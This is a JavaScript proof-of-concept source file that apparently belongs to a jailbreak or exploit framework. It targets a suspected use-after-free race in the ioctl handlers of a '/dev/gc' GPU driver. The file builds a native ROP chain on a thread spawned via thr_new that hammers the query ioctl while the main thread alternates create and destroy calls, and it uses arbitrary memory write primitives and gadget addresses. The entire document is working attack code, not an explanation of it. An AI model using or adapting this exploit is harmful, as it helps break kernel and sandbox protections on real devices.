// probe570 — concurrent GC resource race: a native query thread vs main
// create/destroy on the same slot.
//
// The GC resource handlers (0xc0408121 create / 0xc010811c query /
// 0xc00c810e destroy) are dispatched with no lock in the ioctl stub, and the
// per-ctx slot is checked/stored/freed without an obvious lock in the first
// 0xc0 bytes.  A query that reads the slot pointer after free but before the
// slot is zeroed is a UAF.
//
// fork() is sandbox-filtered and rfork() is EPERM, so use thr_new (probe27):
// a native ROP loop on its own stack, sharing the same fd/ctx.  The thread
// loops query(slot S) while the main thread alternates create(S)/destroy(S).
//
// R0 open | R1 create(S) + thr_new(query loop) | R2..RN alternate destroy/create
const READ = 0x40108129;
const CREATE = 0xc0408121, QUERY = 0xc010811c, DESTROY = 0xc00c810e;
globalThis.POC_ROUNDS = 64;
globalThis.POC_QUIET = true;

let P = 0, fd = -1;
let B16 = 0, B40 = 0, B0C = 0;
let param = 0, tstack = 0, tls = 0, ctid = 0, ptid = 0;
let child = false;

function w32(b, o, v) { write32(b + o, v >>> 0); }
function zero(b, n) { for (let i = 0; i < n; i++) write8(b + i, 0); }
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  B16 = malloc(0x10); B40 = malloc(0x40); B0C = malloc(0x10);
  param = malloc(0x68); tstack = malloc(0x800); tls = malloc(0x40);
  ctid = malloc(8); ptid = malloc(8);
  globalThis.PROBE_OUTPUTS = [];
}
function buildBuffers() {
  // slot S = kind 2, x 0, y 0
  zero(B16, 0x10); w32(B16, 0, 2); w32(B16, 4, 0); w32(B16, 8, 0); w32(B16, 12, 0);
  zero(B40, 0x40); w32(B40, 0, 2); w32(B40, 4, 0); w32(B40, 8, 0); w32(B40, 0x2c, 1);
  zero(B0C, 0x10); w32(B0C, 0, 2); w32(B0C, 4, 0); w32(B0C, 8, 0);
}
function buildThread(t) {
  // chain at tstack+0x400: loop ioctl(fd, QUERY, B16)
  const H = tstack + 0x400;
  let o = H;
  const q = (v) => { write64(o, v); o += 8; };
  const pair = (g, v) => { q(g); q(v); };
  pair(t.pop_rax, 54);
  pair(t.pop_rdi, fd);
  pair(t.pop_rsi, QUERY);
  pair(t.pop_rdx, B16);
  pair(t.pop_rcx, 0);
  pair(t.pop_r8, 0);
  pair(t.pop_r9, 0);
  q(t.syscall_wrapper);
  q(t.pop_rsp);
  q(H);
  zero(param, 0x68);
  write64(param + 0x00, t.pop_rax);   // consumes sentinel, returns into chain
  write64(param + 0x08, 0);
  write64(param + 0x10, tstack);
  write64(param + 0x18, 0x400);
  write64(param + 0x20, tls);
  write64(param + 0x28, 0);
  write64(param + 0x30, ctid);
  write64(param + 0x38, ptid);
  w32(param + 0x40, 0);
  write64(param + 0x48, 0);
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const base = Number(t.errno_fn) - OFFSETS.lk_errno;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  const io = (cmd, buf) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, cmd, buf], tag: 'io' });
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, ER];
  if (R === 1) {
    buildBuffers();
    buildThread(t);
    beacon('POC', `RACE|r=1|create|thr_new fd=${fd}`);
    flush_beacons();
    return [
      io(CREATE, B40),
      { address: base + 0x1d470, args: [param, 0x68], tag: 'thr_new' },
      ER,
    ];
  }
  // alternate destroy/create while the query thread hammers the slot
  const cmd = (R % 2 === 0) ? DESTROY : CREATE; // R1 create, R2 destroy, R3 create...
  beacon('POC', `RACE|r=${R}|${cmd === DESTROY ? 'destroy' : 'create'}`);
  flush_beacons();
  return [io(cmd, cmd === DESTROY ? B0C : B40), ER];
}
function poc_done() {
  const R = globalThis.POC_ROUND;
  if (R === 0) {
    const v = globalThis.POC_PREV;
    fd = v && v[1] !== null && v[1] !== undefined ? Number(BigInt.asIntN(64, v[1])) : -1;
  }
  return false;
}
function poc_finish() { beacon('POC', 'RACEDONE|survived'); flush_beacons(); }
